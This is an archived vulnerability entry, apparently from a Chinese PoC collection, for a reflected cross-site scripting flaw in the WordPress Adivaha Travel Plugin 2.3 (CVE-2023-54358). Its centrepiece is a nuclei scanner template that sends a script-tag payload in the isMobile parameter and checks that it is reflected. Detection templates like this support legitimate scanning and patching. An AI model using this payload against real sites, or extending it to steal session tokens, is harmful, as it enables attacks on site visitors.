---
title: 'wp-adivaha-xss: WordPress Adivaha Travel Plugin 2.3 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Adivaha Travel Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adivaha-xss.yaml
biupoc_url: https://poc.biu.life/ti/ueKy88OaFhevPbVSmmKAmlEIXp7VI2u5PA7XMTvtOZUjO4x-lKFLrYMndqATz3vzjUG3Izcaa4AbNYA69sETD3Sbho2c0jRc8C_Ap_OokZNHEiWj4hvAeV-mLFa0Vw
references:
- https://github.com/advisories/GHSA-46qr-c6wf-gmhj
- https://nvd.nist.gov/vuln/detail/CVE-2023-54358
- https://www.exploit-db.com/exploits/51663
- https://privdayz.com/exploits/wordpress-adivaha-travel-plugin-2-3-reflected-xss/
- https://www.vulncheck.com/advisories/wordpress-adivaha-travel-plugin-reflected-xss-via-ismobile
- https://freshysites.com/security-bulletins/adivaha-travel-plugin-2-3-cve-2023-54358/
- https://cvefeed.io/vuln/detail/CVE-2023-54358
- https://www.sentinelone.com/vulnerability-database/cve-2023-54358/
- https://vulners.com/exploitdb/EDB-ID:51663
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-31725
---

# wp-adivaha-xss: WordPress Adivaha Travel Plugin 2.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ueKy88OaFhevPbVSmmKAmlEIXp7VI2u5PA7XMTvtOZUjO4x-lKFLrYMndqATz3vzjUG3Izcaa4AbNYA69sETD3Sbho2c0jRc8C_Ap_OokZNHEiWj4hvAeV-mLFa0Vw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Adivaha Travel Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials

## PoC

```yaml
id: wp-adivaha-xss

info:
  name: WordPress Adivaha Travel Plugin 2.3 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials
  reference:
    - https://www.exploit-db.com/exploits/51663
  metadata:
    verified: true
    max-request: 1
  tags: wordpress,wp,wp-plugin,xss,adivaha,travel,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/mobile-app/v3/?pid=77A89299&isMobile=%20clq95%22%3E%3Cscript%3Ealert(document.domain)%3C/script%3Elb1ra"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "<script>alert(document.domain)</script>", "travelpayout_flight")'
        condition: and
# digest: 4a0a004730450220112d570e0e198244701649fbb013766195d5e2c483f7ab3071c5271ef8d80003022100c7101feefbea4d8980ab923049be8d781ba873aa7897806bb84a27bab788fb49:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-adivaha-xss-wordpress-adivaha-travel-plugin-2-3-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-adivaha-xss-wordpress-adivaha-travel-plugin-2-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adivaha-xss.yaml
- https://github.com/advisories/GHSA-46qr-c6wf-gmhj
- https://nvd.nist.gov/vuln/detail/CVE-2023-54358
- https://www.exploit-db.com/exploits/51663
- https://privdayz.com/exploits/wordpress-adivaha-travel-plugin-2-3-reflected-xss/
- https://www.vulncheck.com/advisories/wordpress-adivaha-travel-plugin-reflected-xss-via-ismobile
- https://freshysites.com/security-bulletins/adivaha-travel-plugin-2-3-cve-2023-54358/
- https://cvefeed.io/vuln/detail/CVE-2023-54358
- https://www.sentinelone.com/vulnerability-database/cve-2023-54358/
- https://vulners.com/exploitdb/EDB-ID:51663
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-31725
